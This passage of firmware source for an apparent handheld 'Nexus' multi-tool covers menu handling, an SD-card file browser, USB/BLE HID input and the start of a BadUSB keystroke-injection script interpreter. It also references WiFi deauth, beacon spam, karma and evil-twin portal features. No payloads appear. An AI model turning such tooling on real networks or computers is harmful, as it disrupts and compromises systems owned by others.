// Radios follow their Control subtree: on when inside it, off otherwise.
static bool stack_has(Menu* t) {
  for (int i = 0; i <= g_depth; i++) if (g_stack[i] == t) return true;
  return false;
}
static void sync_radios() {
  static bool was_ble = false, was_usb = false;
  bool nb = stack_has(&control_menu);
  bool nu = stack_has(&usb_control_menu);
  if (nb && !was_ble) bhid_start("Nexus");
  if (!nb && was_ble) bhid_stop();
  if (nu && !was_usb) uhid_start("Nexus");
  if (!nu && was_usb) uhid_stop();
  was_ble = nb;
  was_usb = nu;
  static bool was_bs = false;        // stop BLE spam when the BLE subtree is left
  bool nbs = stack_has(&ble_menu);
  if (!nbs && was_bs) blespam_stop();
  was_bs = nbs;
}

// Storage mirrors the radios: mount the SD (and grab the entry buffer) when the
// Storage subtree is on the stack, release both when it leaves.
static void sync_storage() {
  static bool was = false;
  bool now = stack_has(&storage_menu);
  if (now && !was) {
    g_sd_ok = sd_mount();
    if (g_sd_ok && !g_entries) {
      g_entries = (sd_entry_t*)malloc(sizeof(sd_entry_t) * SD_MAX_ENTRIES);
      if (!g_entries) { sd_unmount(); g_sd_ok = false; }
    }
  }
  if (!now && was) {
    if (g_entries) { free(g_entries); g_entries = 0; }
    sd_unmount();
    g_sd_ok = false;
  }
  was = now;
}

static void sync_wifi() {
  static bool was = false;
  bool now = stack_has(&wifi_menu);
  if (now && !was) {
    if (wifi_net_start() && !g_aps)
      g_aps = (wifi_ap_t*)malloc(sizeof(wifi_ap_t) * WIFI_MAX_AP);
  }
  if (!now && was) {
    deauther_stop();     // no-op if not transmitting
    beacon_stop();       // no-op if not transmitting
    karma_stop();        // no-op if not running
    stationscan_stop();  // no-op if not scanning
    cap_stop();          // no-op if portal not running
    cap_cleanup_sd();
    if (g_aps) { free(g_aps); g_aps = 0; }
    wifi_net_stop();
    g_ap_count = 0;
  }
  was = now;
}

// LocalServe mounts SD on entry; each action acquires only the network it needs.
// Leaving stops the file server and releases USB networking, WiFi and SD.
static void sync_localserve() {
  static bool was = false;
  bool now = stack_has(&localserve_menu);
  if (now && !was) g_sd_ok = sd_mount();
  if (!now && was) {
    sniffer_stop();
    ls_http_stop();
    usb_net_stop();
    uhid_stop();                 // Remote (HID) mode may have started USB HID.
    if (g_aps) { free(g_aps); g_aps = 0; }
    wifi_net_stop();
    g_ap_count = 0;
    sd_unmount();
    g_sd_ok = false;
    g_serve_mode = false;
    g_gateway_mode = false;
    g_remote_mode = false;
  }
  was = now;
}

// IR uses only the RMT peripheral; release it when leaving the IR menu.
static void sync_ir() {
  static bool was = false;
  bool now = stack_has(&ir_menu);
  if (!now && was) { ir_blast_stop(); ir_manual_end(); }
  was = now;
}

// Servo uses only LEDC; relax the servo and free the channel when leaving.
static void sync_servo() {
  static bool was = false;
  bool now = stack_has(&servo_menu);
  if (!now && was) { g_servo_run = false; servo_detach(); }
  was = now;
}

static void enter_item(Menu* m) {
  MenuItem* it = &m->items[m->sel];
  switch (it->kind) {
    case KIND_SUBMENU:
      if (g_depth < 7 && it->sub) g_stack[++g_depth] = it->sub;
      break;
    case KIND_ACTION:
      if (it->action) it->action();
      break;
    case KIND_TOGGLE:
      if (it->flag) {
        *it->flag = !*it->flag;
        if (it->on_toggle) it->on_toggle(*it->flag);
      }
      break;
    case KIND_CYCLE:
      if (it->action) it->action();
      break;
    default: break;
  }
}

// returns true if the user pressed ` (exit) this tick (edge-detected)
static bool held_has(const char* h, int n, char c) {
  for (int i = 0; i < n; i++) if (h[i] == c) return true;
  return false;
}
static bool exit_pressed(const char* h, int n) {
  bool now = held_has(h, n, '`');
  bool edge = now && !g_prev_exit;
  g_prev_exit = now;
  return edge;
}
static void leave_screen() {
  g_view = VIEW_MENU;
  g_last = '`';            // suppress stale backtick in menu poll
}

// ---------- HID screen ticks ----------
static void kb_echo(char c) {
  g_ui_dirty = true;
  if (c == 8) {                       // backspace trims the echo
    if (g_kblen > 0) g_kbbuf[--g_kblen] = 0;
    return;
  }
  if (c == '\n' || c == '\r') c = ' ';
  if (c < 0x20) return;
  if (g_kblen >= (int)sizeof(g_kbbuf) - 1) {   // scroll left
    memmove(g_kbbuf, g_kbbuf + 1, g_kblen);
    g_kblen--;
  }
  g_kbbuf[g_kblen++] = c;
  g_kbbuf[g_kblen] = 0;
}
static void tick_kb() {
  char h[8];
  bool shift = false;
  int n = kb_scan_full(h, 8, &shift);
  if (exit_pressed(h, n)) {
    uint8_t empty[6] = {0};
    hid_key(0, empty);
    g_prev_n = 0;
    g_prev_held[0] = 0;
    leave_screen();
    return;
  }
  // echo characters newly pressed since last tick
  for (int i = 0; i < n; i++) {
    char c = h[i];
    if (c == '`') continue;
    bool was = false;
    for (int j = 0; j < g_prev_n; j++) if (g_prev_held[j] == c) { was = true; break; }
    if (!was) {
      char e = c;
      if (shift && e >= 'a' && e <= 'z') e = e - 'a' + 'A';
      kb_echo(e);
    }
  }
  memcpy(g_prev_held, h, n);
  g_prev_n = n;

  uint8_t keys[6] = {0};
  int k = 0;
  for (int i = 0; i < n && k < 6; i++) {
    if (h[i] == '`') continue;
    uint8_t u = ascii_usage(h[i]);
    if (u) keys[k++] = u;
  }
  uint8_t mod = shift ? 0x02 : 0;
  bool changed = (mod != g_last_mod);
  for (int i = 0; i < 6; i++) if (keys[i] != g_last_keys[i]) changed = true;
  if (changed) {
    hid_key(mod, keys);
    memcpy(g_last_keys, keys, sizeof(keys));
    g_last_mod = mod;
  }
}

static void tick_mouse() {
  char h[8];
  int n = kb_scan_full(h, 8, NULL);
  if (exit_pressed(h, n)) {
    if (g_mouse_prev) hid_mouse(0, 0, 0, 0);  // release held buttons
    g_mouse_prev = 0;
    leave_screen();
    return;
  }

  // speed cycle on 's' edge (SLOW -> MED -> FAST)
  bool s_now = held_has(h, n, 's');
  if (s_now && !g_mouse_s_prev) g_mouse_spd_i = (g_mouse_spd_i + 1) % 3;
  g_mouse_s_prev = s_now;
  int8_t sp = MOUSE_SPD[g_mouse_spd_i];

  int8_t dx = 0, dy = 0, whl = 0;
  uint8_t btn = 0;
  if (held_has(h, n, ';')) dy -= sp;
  if (held_has(h, n, '.')) dy += sp;
  if (held_has(h, n, ',')) dx -= sp;
  if (held_has(h, n, '/')) dx += sp;
  if (held_has(h, n, ' ')) btn |= 1;   // left
  if (held_has(h, n, 'm')) btn |= 2;   // right
  if (held_has(h, n, 'n')) btn |= 4;   // middle

  // scroll (throttled ~10/s): k = up, j = down
  bool up = held_has(h, n, 'k');
  bool dn = held_has(h, n, 'j');
  if (up || dn) {
    if (g_mouse_div == 0) whl = up ? 1 : -1;
    g_mouse_div = (g_mouse_div + 1) % 6;
  } else {
    g_mouse_div = 0;
  }

  int8_t whl_disp = up ? 1 : (dn ? -1 : 0);
  static int shown_speed = -1;
  if (btn != g_mouse_btn_disp || whl_disp != g_mouse_whl_disp ||
      shown_speed != g_mouse_spd_i) g_ui_dirty = true;
  shown_speed = g_mouse_spd_i;
  g_mouse_btn_disp = btn;
  g_mouse_whl_disp = whl_disp;

  uint8_t nonzero = (dx || dy || btn || whl) ? 1 : 0;
  if (nonzero || g_mouse_prev) hid_mouse(btn, dx, dy, whl);
  g_mouse_prev = nonzero;
}

static void tick_pad() {
  char h[8];
  int n = kb_scan_full(h, 8, NULL);
  if (exit_pressed(h, n)) {
    hid_pad(0, 0, 0);
    leave_screen();
    return;
  }
  uint16_t btns = 0;
  int8_t x = 0, y = 0;
  if (held_has(h, n, ';')) y = -127;
  if (held_has(h, n, '.')) y = 127;
  if (held_has(h, n, ',')) x = -127;
  if (held_has(h, n, '/')) x = 127;
  if (held_has(h, n, 'a')) btns |= 1 << 0;
  if (held_has(h, n, 's')) btns |= 1 << 1;
  if (held_has(h, n, 'd')) btns |= 1 << 2;
  if (held_has(h, n, 'f')) btns |= 1 << 3;
  if (held_has(h, n, 'q')) btns |= 1 << 4;
  if (held_has(h, n, 'w')) btns |= 1 << 5;
  if (held_has(h, n, ' ')) btns |= 1 << 6;
  if (held_has(h, n, '\n')) btns |= 1 << 7;
  if (btns != g_pad_btns || x != g_pad_x || y != g_pad_y) {
    g_ui_dirty = true;
    hid_pad(btns, x, y);
    g_pad_btns = btns;
    g_pad_x = x;
    g_pad_y = y;
  }
}

// ---------- Storage (microSD) browse screen ----------
static void draw_files() {
  canvas.fillSprite(C_BG);
  // Title = current path, trimmed from the left if too long for the bar.
  const char* title = g_path;
  if (strlen(title) > 22) title = title + strlen(title) - 22;
  draw_statusbar(title);

  canvas.setFont(&fonts::Font2);
  if (g_entry_count == 0) {
    canvas.setTextColor(C_DIM, C_BG);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.drawString("(empty)", 12, LIST_Y + 4);
  }

  char sz[16];
  for (int i = 0; i < VIS; i++) {
    int idx = g_file_top + i;
    if (idx >= g_entry_count) break;
    sd_entry_t* e = &g_entries[idx];
    int y = LIST_Y + i * ROW_H;
    bool sel = (idx == g_file_sel);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);

    canvas.setTextDatum(textdatum_t::top_left);
    canvas.setTextColor(e->is_dir ? C_ACCENT : C_TEXT, sel ? C_SELBG : C_BG);
    char nm[SD_NAME_MAX + 2];
    snprintf(nm, sizeof(nm), "%s%s", e->is_dir ? "/" : " ", e->name);
    canvas.drawString(nm, 12, y + 3);

    canvas.setTextDatum(textdatum_t::top_right);
    canvas.setTextColor(C_DIM, sel ? C_SELBG : C_BG);
    if (e->is_dir) canvas.drawString("dir", W - 12, y + 3);
    else { fmt_size(e->size, sz, sizeof(sz)); canvas.drawString(sz, W - 12, y + 3); }
  }

  // Footer: entry count (+ truncation flag) and hints.
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  char ft[40];
  snprintf(ft, sizeof(ft), "%d%s  tab act  , up",
           g_entry_count, g_entries_trunc ? "+" : "");
  canvas.drawString(ft, 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

// Append `name` to g_path (descend into a folder).
static bool path_push(const char* name) {
  size_t n = strlen(g_path);
  size_t slash = (n == 0 || g_path[n - 1] != '/') ? 1 : 0;
  size_t len = strlen(name);
  if (n + slash + len >= sizeof(g_path)) return false;
  if (slash) g_path[n++] = '/';
  memcpy(g_path + n, name, len + 1);
  return true;
}
// Drop the last path component (go up). Returns false if already at root.
static bool path_pop() {
  if (strcmp(g_path, "/") == 0) return false;
  size_t n = strlen(g_path);
  if (n && g_path[n - 1] == '/') g_path[--n] = 0;     // drop trailing slash
  while (n && g_path[n - 1] != '/') g_path[--n] = 0;  // drop component
  if (n == 0) strcpy(g_path, "/");
  else if (n > 1 && g_path[n - 1] == '/') g_path[n - 1] = 0;
  return true;
}

static void tick_files() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case ';':
      if (g_file_sel > 0) g_file_sel--;
      if (g_file_sel < g_file_top) g_file_top = g_file_sel;
      break;
    case '.':
      if (g_file_sel < g_entry_count - 1) g_file_sel++;
      if (g_file_sel >= g_file_top + VIS) g_file_top = g_file_sel - VIS + 1;
      break;
    case '\t':
      open_actions();
      break;
    case '/':
    case '\n':
    case '\r': {
      if (g_entry_count == 0) { open_actions(); break; }
      sd_entry_t* e = &g_entries[g_file_sel];
      if (e->is_dir) {
        if (path_push(e->name)) files_reload();
        else show_msg("STORAGE", "Path too long.\nGo up a folder.");
      } else open_actions();
      break;
    }
    case ',':
      if (path_pop()) files_reload();      // up one level
      else leave_screen();                 // at root -> back to Storage menu
      break;
    case '`':
      leave_screen();
      break;
    default: break;
  }
}

// ---------- Storage write ops: action sheet / text input / delete confirm ----------
static void open_actions() {
  g_act_n = 0; g_act_sel = 0;
  if (g_entry_count > 0) {
    g_act_labels[g_act_n] = "Open";   g_act_codes[g_act_n++] = A_OPEN;
    g_act_labels[g_act_n] = "Rename"; g_act_codes[g_act_n++] = A_RENAME;
    g_act_labels[g_act_n] = "Delete"; g_act_codes[g_act_n++] = A_DELETE;
  }
  g_act_labels[g_act_n] = "New File";   g_act_codes[g_act_n++] = A_NEWFILE;
  g_act_labels[g_act_n] = "New Folder"; g_act_codes[g_act_n++] = A_NEWDIR;
  g_view = VIEW_FILEACT;
}

static void begin_text(int mode, const char* preset) {
  g_ui_dirty = true;
  g_tin_mode = mode;
  g_tin_len = 0; g_tin[0] = 0;
  if (preset) {
    strncpy(g_tin, preset, SD_NAME_MAX - 1);
    g_tin[SD_NAME_MAX - 1] = 0;
    g_tin_len = strlen(g_tin);
  }
  // Absorb keys still held from the action-sheet selection (e.g. the Enter
  // that chose this item) so tick_textin does not see them as fresh presses.
  char hld[8];
  g_prev_n = kb_scan_full(hld, 8, NULL);
  memcpy(g_prev_held, hld, g_prev_n);
  g_view = VIEW_TEXTIN;
}

static void do_action(int code) {
  sd_entry_t* e = (g_entry_count > 0) ? &g_entries[g_file_sel] : 0;
  switch (code) {
    case A_OPEN:
      if (!e) break;
      if (e->is_dir) {
        if (path_push(e->name)) { files_reload(); g_view = VIEW_FILES; }
        else show_msg("STORAGE", "Path too long.\nGo up a folder.");
      }
      else {
        char sz[16]; fmt_size(e->size, sz, sizeof(sz));
        snprintf(g_sd_info_buf, sizeof(g_sd_info_buf), "%s\nsize  %s", e->name, sz);
        show_msg("FILE", g_sd_info_buf);
      }
      break;
    case A_RENAME:
      if (!e) break;
      strncpy(g_rename_old, e->name, SD_NAME_MAX - 1); g_rename_old[SD_NAME_MAX - 1] = 0;
      begin_text(TIN_RENAME, e->name);
      break;
    case A_DELETE:
      if (!e) break;
      strncpy(g_del_name, e->name, SD_NAME_MAX - 1); g_del_name[SD_NAME_MAX - 1] = 0;
      g_del_isdir = e->is_dir;
      g_view = VIEW_CONFIRM;
      break;
    case A_NEWFILE: begin_text(TIN_NEWFILE, 0); break;
    case A_NEWDIR:  begin_text(TIN_NEWDIR, 0);  break;
    default: break;
  }
}

static bool name_valid(const char* sname) {
  if (!sname[0] || !strcmp(sname, ".") || !strcmp(sname, "..")) return false;
  for (const char* q = sname; *q; q++)
    if (*q == '/' || *q == '\\' || (unsigned char)*q < 0x20) return false;
  return true;
}

static void do_wifi_connect(const char* ssid, const char* pass) {
  canvas.fillSprite(C_BG);
  draw_statusbar("WiFi");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.setTextColor(C_ACCENT, C_BG);
  canvas.drawString("Connecting to", W / 2, H / 2 - 12);
  canvas.drawString(ssid, W / 2, H / 2 + 8);
  canvas.pushSprite(LMARGIN, 0);
  g_wifi_connected = (wifi_net_connect(ssid, pass, 12000) == 1);
  g_wifi_inet = -1;
  if (g_wifi_connected) { if (pass && pass[0]) wifi_cred_save(ssid, pass); }
  else if (g_wifi_from_saved) { wifi_cred_forget(ssid); }
  if (g_wifi_connected && !g_serve_mode && !g_gateway_mode && !g_remote_mode) {
    canvas.fillSprite(C_BG);
    draw_statusbar("WiFi");
    canvas.setTextDatum(textdatum_t::middle_center);
    canvas.setTextColor(C_ACCENT, C_BG);
    canvas.drawString("Checking internet...", W / 2, H / 2);
    canvas.pushSprite(LMARGIN, 0);
    g_wifi_inet = wifi_net_check_internet();
  }
  if (g_wifi_connected && g_gateway_mode) {
    char ip[20] = "?", gw[20];
    wifi_net_sta_ipinfo(ip, gw, sizeof(ip));
    uhid_stop();                       // gateway needs the USB-OTG PHY
    bool ncm = usb_net_start();
    bool nat = ncm && usb_net_gateway_enable();
    if (nat) {
      snprintf(g_wifi_stat, sizeof(g_wifi_stat),
        "Internet shared!\nWiFi: %s\nUplink IP: %s\n\nPlug USB into a PC;\nit goes online via\n192.168.7.1", ssid, ip);
    } else {
      snprintf(g_wifi_stat, sizeof(g_wifi_stat),
        "Gateway FAILED.\n%s", ncm ? usb_net_last_err() : "USB-NCM did not start");
    }
    g_gateway_mode = false;
    show_msg("GATEWAY", g_wifi_stat);
    return;
  }
  if (g_wifi_connected && g_serve_mode) {
    char ip[20] = "?", gw[20];
    wifi_net_sta_ipinfo(ip, gw, sizeof(ip));
    bool up = ls_http_start();
    snprintf(g_wifi_stat, sizeof(g_wifi_stat),
      up ? "Serving /sites at\nhttp://%s/\n\nOpen on any device\non this network."
         : "Server start FAILED.\nCard not mounted?\n(%s)", ip);
    g_serve_mode = false;
    show_msg("LOCALSERVE", g_wifi_stat);
    return;
  }
  if (g_wifi_connected && g_remote_mode) {
    char ip[20] = "?", gw[20];
    wifi_net_sta_ipinfo(ip, gw, sizeof(ip));
    uhid_start("Nexus");             // USB HID output to the connected PC
    bool up = ls_http_start();       // WiFi web UI that drives the HID
    snprintf(g_wifi_stat, sizeof(g_wifi_stat),
      up ? "HID Remote ready!\nOn your phone open\nhttp://%s/remote/\n\nScreen sleeps once\na client connects;\nrestart to exit."
         : "Server start FAILED.\nCard not mounted?\n(%s)", ip);
    g_remote_mode = false;
    show_msg("REMOTE HID", g_wifi_stat);
    return;
  }
  g_view = VIEW_WIFISTAT;
}

static void do_hotspot_start() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Hotspot");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.setTextColor(C_ACCENT, C_BG);
  canvas.drawString("Starting AP...", W / 2, H / 2);
  canvas.pushSprite(LMARGIN, 0);
  if (!wifi_net_ap_start(g_ap_ssid, g_ap_pass)) { show_msg("HOTSPOT", "Failed to start AP."); return; }
  g_view = VIEW_HOTSPOT;
}

static void commit_wifi_text() {
  if (g_tin_mode == TIN_WIFIPASS) {
    strncpy(g_wifi_pass, g_tin, sizeof(g_wifi_pass) - 1);
    g_wifi_pass[sizeof(g_wifi_pass) - 1] = 0;
    g_wifi_from_saved = false;
    do_wifi_connect(g_wifi_ssel, g_wifi_pass);
  } else if (g_tin_mode == TIN_APSSID) {
    if (!g_tin[0]) { show_msg("HOTSPOT", "Name cannot\nbe empty."); return; }
    strncpy(g_ap_ssid, g_tin, sizeof(g_ap_ssid) - 1);
    g_ap_ssid[sizeof(g_ap_ssid) - 1] = 0;
    begin_text(TIN_APPASS, "");
  } else if (g_tin_mode == TIN_APPASS) {
    strncpy(g_ap_pass, g_tin, sizeof(g_ap_pass) - 1);
    g_ap_pass[sizeof(g_ap_pass) - 1] = 0;
    do_hotspot_start();
  } else if (g_tin_mode == TIN_CAPNAME) {
    if (!g_tin[0]) { show_msg("EVIL-TWIN", "Name cannot\nbe empty."); return; }
    strncpy(g_cap_name, g_tin, sizeof(g_cap_name) - 1);
    g_cap_name[sizeof(g_cap_name) - 1] = 0;
    cap_open_picker();
  }
}

static void commit_text() {
  if (g_tin_mode >= TIN_WIFIPASS) { commit_wifi_text(); return; }
  if (!name_valid(g_tin)) { show_msg("NAME", "Invalid name.\nNo / or backslash,\nnot empty."); return; }
  char rel[400];
  bool ok = false;
  if (g_tin_mode == TIN_RENAME) {
    char oldrel[400];
    entry_rel(g_rename_old, oldrel, sizeof(oldrel));
    entry_rel(g_tin, rel, sizeof(rel));
    ok = sd_rename(oldrel, rel);
  } else if (g_tin_mode == TIN_NEWFILE) {
    entry_rel(g_tin, rel, sizeof(rel));
    ok = sd_make_file(rel);
  } else if (g_tin_mode == TIN_NEWDIR) {
    entry_rel(g_tin, rel, sizeof(rel));
    ok = sd_make_dir(rel);
  }
  if (!ok) { show_msg("STORAGE", "Operation failed.\nName may exist\nor card is full."); return; }
  files_reload();
  g_view = VIEW_FILES;
}

static void draw_fileact() {
  canvas.fillSprite(C_BG);
  const char* t = (g_entry_count > 0) ? g_entries[g_file_sel].name : "ACTIONS";
  draw_statusbar(t);
  canvas.setFont(&fonts::Font2);
  for (int i = 0; i < g_act_n; i++) {
    int y = LIST_Y + i * ROW_H;
    bool sel = (i == g_act_sel);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);
    bool danger = (g_act_codes[i] == A_DELETE);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.setTextColor(danger ? C_RED : C_TEXT, sel ? C_SELBG : C_BG);
    canvas.drawString(g_act_labels[i], 14, y + 3);
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret ok   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_fileact() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case ';': if (g_act_sel > 0) g_act_sel--; break;
    case '.': if (g_act_sel < g_act_n - 1) g_act_sel++; break;
    case '/':
    case '\n':
    case '\r': do_action(g_act_codes[g_act_sel]); break;
    case ',':
    case '`': g_view = VIEW_FILES; break;
    default: break;
  }
}

static void draw_textin() {
  canvas.fillSprite(C_BG);
  const char* ttl = (g_tin_mode == TIN_RENAME)   ? "Rename"
                  : (g_tin_mode == TIN_NEWFILE)  ? "New File"
                  : (g_tin_mode == TIN_NEWDIR)   ? "New Folder"
                  : (g_tin_mode == TIN_WIFIPASS) ? "WiFi Password"
                  : (g_tin_mode == TIN_APSSID)   ? "Hotspot Name" : "Hotspot Pass";
  draw_statusbar(ttl);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("name:", 10, LIST_Y + 2);
  int by = LIST_Y + 24;
  canvas.drawRoundRect(8, by, W - 16, 26, 3, C_DIM);
  canvas.setTextColor(C_ACCENT, C_BG);
  char shown[SD_NAME_MAX + 2];
  snprintf(shown, sizeof(shown), "%s_", g_tin);
  canvas.drawString(shown, 14, by + 5);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret save   ` cancel", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_textin() {
  char h[8];
  bool shift = false;
  int n = kb_scan_full(h, 8, &shift);
  for (int i = 0; i < n; i++) {
    char c = h[i];
    bool was = false;
    for (int j = 0; j < g_prev_n; j++) if (g_prev_held[j] == c) { was = true; break; }
    if (was) continue;
    g_ui_dirty = true;
    if (c == '`') { g_prev_n = 0; g_prev_held[0] = 0;
      g_view = (g_tin_mode == TIN_WIFIPASS) ? VIEW_WIFISCAN
             : (g_tin_mode >= TIN_APSSID)   ? VIEW_MENU : VIEW_FILEACT;
      return; }
    if (c == '\n' || c == '\r') { memcpy(g_prev_held, h, n); g_prev_n = n; commit_text(); return; }
    if (c == 0x08) { if (g_tin_len > 0) g_tin[--g_tin_len] = 0; continue; }
    if (c == '\t') continue;
    if ((unsigned char)c < 0x20) continue;
    if (g_tin_mode < TIN_WIFIPASS && (c == '/' || c == '\\')) continue;
    char e = c;
    if (shift && e >= 'a' && e <= 'z') e = e - 'a' + 'A';
    if (g_tin_len < SD_NAME_MAX - 1) { g_tin[g_tin_len++] = e; g_tin[g_tin_len] = 0; }
  }
  memcpy(g_prev_held, h, n);
  g_prev_n = n;
}

static void draw_confirm() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Delete?");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString(g_del_isdir ? "Delete folder:" : "Delete file:", 10, LIST_Y + 2);
  canvas.setTextColor(C_RED, C_BG);
  char nm[SD_NAME_MAX + 2];
  snprintf(nm, sizeof(nm), "%s", g_del_name);
  canvas.drawString(nm, 10, LIST_Y + 26);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret delete   , cancel", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_confirm() {
  char k = kb_poll();
  if (!k) return;
  if (k == '/' || k == '\n' || k == '\r') {
    char rel[400];
    entry_rel(g_del_name, rel, sizeof(rel));
    bool ok = sd_delete(rel, g_del_isdir);
    if (!ok) { show_msg("STORAGE", g_del_isdir ? "Folder not empty\nor delete failed." : "Delete failed."); return; }
    files_reload();
    g_view = VIEW_FILES;
  } else if (k == ',' || k == '`') {
    g_view = VIEW_FILES;
  }
}

// ======================= DUCK (BadUSB) =======================
#define DUCK_MAX         64
#define DUCK_SCRIPT_MAX  8192
static sd_entry_t* g_duck = 0;
static int  g_duck_count = 0, g_duck_sel = 0, g_duck_top = 0;
static bool g_duck_ok = false;
static int  g_duckrun_idx = 0;
static int  g_duckrun_state = 0;   // 0 idle, 1 running, 2 done
static int  g_duck_chardelay = 5;  // ms between characters
static int  g_duck_defdelay  = 0;  // ms after each command

// ASCII -> HID usage (US layout) + whether Shift is needed.
static bool char_to_hid(char c, uint8_t* u, bool* sh) {
  *sh = false;
  if (c >= 'a' && c <= 'z') { *u = 4 + (c - 'a'); return true; }
  if (c >= 'A' && c <= 'Z') { *u = 4 + (c - 'A'); *sh = true; return true; }
  if (c >= '1' && c <= '9') { *u = 0x1E + (c - '1'); return true; }
  switch (c) {
    case '0': *u = 0x27; return true;
    case '!': *u = 0x1E; *sh = true; return true;
    case '@': *u = 0x1F; *sh = true; return true;
    case '#': *u = 0x20; *sh = true; return true;
    case '$': *u = 0x21; *sh = true; return true;
    case '%': *u = 0x22; *sh = true; return true;
    case '^': *u = 0x23; *sh = true; return true;
    case '&': *u = 0x24; *sh = true; return true;
    case '*': *u = 0x25; *sh = true; return true;
    case '(': *u = 0x26; *sh = true; return true;
    case ')': *u = 0x27; *sh = true; return true;
    case ' ': *u = 0x2C; return true;
    case '-': *u = 0x2D; return true;
    case '_': *u = 0x2D; *sh = true; return true;
    case '=': *u = 0x2E; return true;
    case '+': *u = 0x2E; *sh = true; return true;
    case '[': *u = 0x2F; return true;
    case '{': *u = 0x2F; *sh = true; return true;
    case ']': *u = 0x30; return true;
    case '}': *u = 0x30; *sh = true; return true;
    case '\\': *u = 0x31; return true;
    case '|': *u = 0x31; *sh = true; return true;
    case ';': *u = 0x33; return true;
    case ':': *u = 0x33; *sh = true; return true;
    case '\'': *u = 0x34; return true;
    case '"': *u = 0x34; *sh = true; return true;
    case '`': *u = 0x35; return true;
    case '~': *u = 0x35; *sh = true; return true;
    case ',': *u = 0x36; return true;
    case '<': *u = 0x36; *sh = true; return true;
    case '.': *u = 0x37; return true;
    case '>': *u = 0x37; *sh = true; return true;
    case '/': *u = 0x38; return true;
    case '?': *u = 0x38; *sh = true; return true;
    case '\t': *u = 0x2B; return true;
    case '\n': case '\r': *u = 0x28; return true;
    default: return false;
  }
}

static void duck_press(uint8_t mod, uint8_t usage) {
  uint8_t keys[6] = { usage, 0, 0, 0, 0, 0 };
  hid_key(mod, keys);
  vTaskDelay(pdMS_TO_TICKS(2));
  uint8_t empty[6] = {0};
  hid_key(0, empty);
}
static void duck_type_char(char c) {
  uint8_t u; bool sh;
  if (!char_to_hid(c, &u, &sh)) return;
  duck_press(sh ? 0x02 : 0, u);
  vTaskDelay(pdMS_TO_TICKS(g_duck_chardelay));
}
static void duck_type_string(const char* str) { for (; *str; str++) duck_type_char(*str); }

static bool is_mod_token(const char* t, uint8_t* mbit) {
  if (!strcasecmp(t,"GUI") || !strcasecmp(t,"WINDOWS") || !strcasecmp(t,"COMMAND") || !strcasecmp(t,"META")) { *mbit = 0x08; return true; }
  if (!strcasecmp(t,"CTRL") || !strcasecmp(t,"CONTROL")) { *mbit = 0x01; return true; }
  if (!strcasecmp(t,"ALT")  || !strcasecmp(t,"OPTION"))  { *mbit = 0x04; return true; }
  if (!strcasecmp(t,"SHIFT")) { *mbit = 0x02; return true; }
  return false;
}
static bool key_token_usage(const char* t, uint8_t* u, bool* sh) {
  *sh = false;
  if (strlen(t) == 1) return char_to_hid(t[0], u, sh);
  if ((t[0]=='F'||t[0]=='f') && isdigit((unsigned char)t[1])) {
    int n = atoi(t + 1); if (n >= 1 && n <= 12) { *u = 0x3A + (n - 1); return true; }
  }
  if (!strcasecmp(t,"ENTER")||!strcasecmp(t,"RETURN")) { *u=0x28; return true; }
  if (!strcasecmp(t,"ESC")||!strcasecmp(t,"ESCAPE"))   { *u=0x29; return true; }
  if (!strcasecmp(t,"BACKSPACE"))  { *u=0x2A; return true; }
  if (!strcasecmp(t,"TAB"))        { *u=0x2B; return true; }
  if (!strcasecmp(t,"SPACE"))      { *u=0x2C; return true; }
  if (!strcasecmp(t,"CAPSLOCK"))   { *u=0x39; return true; }
  if (!strcasecmp(t,"DELETE")||!strcasecmp(t,"DEL")) { *u=0x4C; return true; }
  if (!strcasecmp(t,"INSERT"))     { *u=0x49; return true; }
  if (!strcasecmp(t,"HOME"))       { *u=0x4A; return true; }
  if (!strcasecmp(t,"END"))        { *u=0x4D; return true; }
  if (!strcasecmp(t,"PAGEUP"))     { *u=0x4B; return true; }
  if (!strcasecmp(t,"PAGEDOWN"))   { *u=0x4E; return true; }
  if (!strcasecmp(t,"UP")||!strcasecmp(t,"UPARROW"))       { *u=0x52; return true; }
  if (!strcasecmp(t,"DOWN")||!strcasecmp(t,"DOWNARROW"))   { *u=0x51; return true; }
  if (!strcasecmp(t,"LEFT")||!strcasecmp(t,"LEFTARROW"))   { *u=0x50; return true; }
  if (!strcasecmp(t,"RIGHT")||!strcasecmp(t,"RIGHTARROW")) { *u=0x4F; return true; }
  if (!strcasecmp(t,"PRINTSCREEN")) { *u=0x46; return true; }
  if (!strcasecmp(t,"MENU")||!strcasecmp(t,"APP")) { *u=0x65; return true; }
  return false;
}

static bool duck_check_abort() {
  char h[8]; int n = kb_scan_full(h, 8, NULL);
  for (int i = 0; i < n; i++) if (h[i] == '`') return true;
  return false;
}

// Execute one script line (mutates `line`).
static void duck_exec_line(char* line) {
  char* p = line;
  while (*p == ' ' || *p == '\t') p++;
  if (*p == 0) return;
  char cmd[16]; int ci = 0; char* q = p;
  while (*q && *q != ' ' && *q != '\t' && ci < 15) cmd[ci++] = *q++;
